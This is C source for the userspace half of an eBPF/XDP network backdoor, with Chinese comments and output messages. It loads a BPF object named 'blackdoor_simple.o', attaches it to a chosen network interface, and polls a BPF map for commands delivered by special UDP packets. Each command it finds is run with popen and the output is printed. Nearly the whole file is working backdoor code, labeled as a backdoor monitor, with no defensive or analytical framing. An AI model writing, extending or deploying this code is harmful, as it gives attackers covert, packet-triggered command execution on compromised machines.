#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <signal.h>
#include <net/if.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <fcntl.h>
#include <linux/if_xdp.h>
#include <bpf/bpf.h>
#include <bpf/libbpf.h>

struct blacker_door_command {
    char cmd[100];
    __u32 processed;
};

static volatile sig_atomic_t running = 1;

static void handle_signal(int sig) {
    (void)sig;
    running = 0;
}

static void libbpf_print_fn(enum libbpf_print_level level,
                            const char *format, va_list args) {
    if (level == LIBBPF_DEBUG)
        return;
    vfprintf(stderr, format, args);
}

// 执行命令并获取输出
static int execute_command(const char *cmd, char *output, size_t output_size) {
    FILE *fp;
    char buffer[128];
    int total_written = 0;
    
    // 清空输出缓冲区
    if (output && output_size > 0) {
        output[0] = '\0';
    }
    
    // 执行命令
    fp = popen(cmd, "r");
    if (fp == NULL) {
        return -1;
    }
    
    // 读取命令输出
    while (fgets(buffer, sizeof(buffer), fp) != NULL) {
        if (output && total_written < (int)output_size - 1) {
            int len = strlen(buffer);
            if (total_written + len < (int)output_size - 1) {
                strcat(output, buffer);
                total_written += len;
            } else {
                break;
            }
        }
    }
    
    int status = pclose(fp);
    return WEXITSTATUS(status);
}

int main(int argc, char **argv) {
    struct bpf_object *obj = NULL;
    struct bpf_program *prog = NULL;
    int map_fd = -1;
    int prog_fd = -1;
    int ifindex = 0;
    const char *obj_path = "blackdoor_simple.o";
    const char *prog_name = "blackdoor_s1mple";
    const char *map_name = "commands";
    __u32 xdp_flags = 2;

    if (argc != 2) {
        fprintf(stderr, "用法: %s <接口名>\n", argv[0]);
        fprintf(stderr, "示例: sudo %s ens33\n", argv[0]);
        return 1;
    }

    signal(SIGINT, handle_signal);
    signal(SIGTERM, handle_signal);

    libbpf_set_print((libbpf_print_fn_t)libbpf_print_fn);

    ifindex = if_nametoindex(argv[1]);
    if (!ifindex) {
        fprintf(stderr, "错误: 找不到接口 %s\n", argv[1]);
        return 1;
    }

    printf("=== 后门监控 ===\n");
    printf("接口: %s (索引: %d)\n", argv[1], ifindex);
    printf("等待接收特殊 UDP 数据包并由 BPF 写入 map '%s'\n", map_name);

    // 1) 打开并加载 BPF 对象
    obj = bpf_object__open_file(obj_path, NULL);
    if (!obj) {
        fprintf(stderr, "错误: 无法打开 BPF 对象文件 %s\n", obj_path);
        fprintf(stderr, "提示: 请先编译生成 .o\n");
        return 1;
    }

    if (bpf_object__load(obj)) {
        fprintf(stderr, "错误: 无法加载 BPF 对象: %s\n", strerror(errno));
        bpf_object__close(obj);
        return 1;
    }
    printf("✓ BPF 对象加载成功: %s\n", obj_path);

    // 2) 找到程序并挂载到 XDP
    prog = bpf_object__find_program_by_name(obj, prog_name);
    if (!prog) {
        fprintf(stderr, "错误: 找不到程序 '%s'\n", prog_name);
        bpf_object__close(obj);
        return 1;
    }

    prog_fd = bpf_program__fd(prog);
    if (prog_fd < 0) {
        fprintf(stderr, "错误: 无法获取程序 FD\n");
        bpf_object__close(obj);
        return 1;
    }

    if (bpf_set_link_xdp_fd(ifindex, prog_fd, xdp_flags) < 0) {
        fprintf(stderr, "错误: 附加到接口失败: %s\n", strerror(errno));
        bpf_object__close(obj);
        return 1;
    }
    printf("XDP 程序已附加到接口 (SKB/xdpgeneric)\n");

    // 3) 获取 map fd
    map_fd = bpf_object__find_map_fd_by_name(obj, map_name);
    if (map_fd < 0) {
        fprintf(stderr, "错误: 找不到 map '%s'\n", map_name);
        bpf_set_link_xdp_fd(ifindex, -1, xdp_flags);
        bpf_object__close(obj);
        return 1;
    }
    printf("获取 map '%s' 成功，开始监控...\n\n", map_name);

    // 4) 主循环：读取并执行命令
    __u32 key = 0;
    struct blacker_door_command cmd_entry;
    char command_output[1024] = {0};

    while (running) {
        if (bpf_map_lookup_elem(map_fd, &key, &cmd_entry) == 0) {
            if (cmd_entry.processed == 0) {
                // 确保字符串以 0 结尾
                cmd_entry.cmd[sizeof(cmd_entry.cmd) - 1] = '\0';
                
                printf("收到新命令: %s\n", cmd_entry.cmd);
                printf("执行命令...\n");
                
                // 执行命令
                int exit_status = execute_command(cmd_entry.cmd, command_output, sizeof(command_output));
                
                if (exit_status == 0) {
                    printf("命令执行成功\n");
                    if (strlen(command_output) > 0) {
                        printf("命令输出:\n%s\n", command_output);
                    }
                } else {
                    printf("命令执行失败 (退出码: %d)\n", exit_status);
                    if (strlen(command_output) > 0) {
                        printf("错误输出:\n%s\n", command_output);
                    }
                }
                
                // 标记为已处理
                cmd_entry.processed = 1;
                if (bpf_map_update_elem(map_fd, &key, &cmd_entry, BPF_ANY) != 0) {
                    fprintf(stderr, "警告: 更新 processed 失败: %s\n", strerror(errno));
                }
                
                printf("等待下一个...\n\n");
            }
        }
        usleep(200 * 1000);
    }

    printf("\n正在卸载 XDP 程序...\n");
    if (bpf_set_link_xdp_fd(ifindex, -1, xdp_flags) < 0) {
        fprintf(stderr, "卸载失败: %s\n", strerror(errno));
    } else {
        printf("✓ 已卸载\n");
    }

    bpf_object__close(obj);
    printf("程序退出。\n");
    return 0;
}